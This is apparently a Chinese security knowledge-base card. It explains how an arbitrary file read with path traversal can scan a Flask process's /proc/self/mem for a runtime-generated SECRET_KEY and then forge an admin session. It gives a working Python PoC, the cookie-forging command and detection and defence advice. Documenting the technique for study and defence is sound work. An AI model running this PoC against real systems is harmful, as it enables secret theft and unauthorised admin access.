---
id: web-python-framework-flask-proc-self-mem-secret-key-scan
title: 任意文件读取按 /proc/self/maps 遍历 /proc/self/mem 内存段，扫描运行时生成的 Flask SECRET_KEY 再伪造 session
type: scenario
domain: web
path: web/python/framework
technique: proc-self-mem-secret-key-scan-session-forge
aliases:
- /proc/self/mem 读 SECRET_KEY
- Flask 内存扫描密钥
- proc/self/maps mem secret key
- uuid4 SECRET_KEY 泄露
- PID 爆破 /proc
tags:
- python
- flask
- session-forgery
- secret-key
- proc-self
- memory-scan
- file-read
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V767
  verified_at: '2026-11-14T15:57:42+08:00'
  notes: '已对照原文全文核对（本篇无图片）：密钥格式 app.config[''SECRET_KEY'']=str(uuid.uuid4()).replace(''-'','''')+''*abcdefgh''、读 /proc/self/maps 取 rw 段、带 start/end 读 /proc/self/mem、正则 [a-z0-9]{32}\*abcdefgh 提取、flask_session_cookie_manager3.py encode -t "{''name'': ''admin''}" 伪造、self 被过滤时 PID 爆破，均与原文一致。dedup 边界成立：最相近的 web-python-ssti-flask-file-read-secret-key-session-forge 是硬编码密钥经 /proc/self/cwd 读 key.py 获得，本卡针对 uuid4 运行时生成、不落盘的密钥需 maps/mem 分段扫描，触发条件与 PoC 不同，非同链，两卡并列合理。原文未标注组件版本，未设 affected_versions；无源码/截图展示最终管理员登录，confidence=medium 合理。未验证点：未对真实目标复现内存扫描。'
---

## 一句话结论

Flask 的 `SECRET_KEY` 若在启动时用 `uuid4()` 动态生成、只存在于 `app.config` 内存中，仅靠读源码/配置文件拿不到；当站点存在支持偏移量的任意文件读取时，可按 `/proc/self/maps` 列出可读内存段，再分段读取 `/proc/self/mem` 并正则扫描密钥格式，拿到 key 后即可用 flask-session-cookie-manager 伪造任意 session。

## 原理

- Flask 默认使用客户端 session：内容 base64 可见，靠 `SECRET_KEY` 做 HMAC 签名防篡改。拿到 key 即可签发任意 session（如 `{'name':'admin'}`）。
- 动态密钥不落盘：`app.config['SECRET_KEY'] = str(uuid.uuid4()).replace('-','') + '*abcdefgh'` 只存在于进程堆内存，读 `/proc/self/cwd/app.py`、`config.py` 都拿不到真实值。
- `/proc/self/maps` 给出当前进程的虚拟内存映射（地址范围与权限）；`/proc/self/mem` 是进程内存的按字节视图。直接从头读 mem 会访问未映射区域导致 EIO/进程异常，必须先解析 maps，只读取 `rw` 段。
- 读取接口只有支持 `start/end`（或内部 `seek`）偏移才能按段读 mem；读出原始字节后用正则匹配密钥特征（如 32 位小写字母数字 + `*abcdefgh`）即可定位。
- 若 `self` 被 WAF/过滤，可用 PID 爆破：`/proc/<pid>/maps`、`/proc/<pid>/mem` 对自身进程同样有效（遍历 `/proc` 数字目录找到 Flask 进程）。

## 触发条件

- 存在任意文件读取接口，且支持偏移/范围读取（能 seek 到指定地址段）；
- Flask 的 SECRET_KEY 运行时可预测格式或带已知前后缀，便于正则匹配；
- 目标可读 `/proc/self/maps` 与 `/proc/self/mem`（容器内通常可读，需与进程同用户/权限）。

## 利用步骤

1. 读 `/proc/self/maps`，正则提取所有 `rw` 段（`([0-9a-f]+)-([0-9a-f]+) rw`）。
2. 对每段调用文件读取接口：`?file=../../proc/self/mem&start=<start>&end=<end>`。
3. 在返回内容中按密钥格式正则搜索（如 `[a-z0-9]{32}\*abcdefgh`），命中即得 SECRET_KEY。
4. 用 `flask_session_cookie_manager3.py encode -s <key> -t "{'name': 'admin'}"` 生成 session，替换 Cookie 后以管理员身份访问。

## PoC

```python
import re, requests
url = 'http://target/'
bypass = '../..'
maps = requests.get(url + f'info?file={bypass}/proc/self/maps').text.split('\n')
for line in maps:
    m = re.match(r'([0-9a-f]+)-([0-9a-f]+) rw', line)
    if not m:
        continue
    start, end = int(m.group(1), 16), int(m.group(2), 16)
    res = requests.get(f'{url}/info?file={bypass}/proc/self/mem&start={start}&end={end}')
    key = re.findall(r'[a-z0-9]{32}\*abcdefgh', res.text)
    if key:
        print('SECRET_KEY:', key[0]); break
```

```bash
python3 flask_session_cookie_manager3.py encode -s "<key>" -t "{'name': 'admin'}"
```

## 变体与关联

- 变体：`self` 被过滤时用 `/proc/<pid>/maps|mem` 做 PID 爆破；密钥前后缀已知时直接搜前后缀。
- 变体：密钥在 `app.py`/`config.py` 中硬编码时只需 `/proc/self/cwd/` 读文件，无需 mem 扫描。
- 关联：[[web-python-ssti-flask-file-read-secret-key-session-forge]]（文件读 key.py 泄 key）、[[web-python-framework-flask-session-weak-secret-bruteforce-forge-enum]]（flask-unsign 爆破/伪造）、[[ctf-pwn-proc-self-mem-rodata-string-patch]]（/proc/self/mem 写内存的姊妹技巧）。

## 检测与防御

- 检测：文件读取接口出现 `/proc/self/maps`、`/proc/self/mem` 或数字 PID 路径；响应体含大段二进制/内存数据。
- 防御：禁止路径穿越与伪文件读取（白名单目录、realpath 校验、禁止 /proc）；Flask 使用服务端 session 或定期轮换强随机 SECRET_KEY；生产环境不暴露文件读取类调试接口。
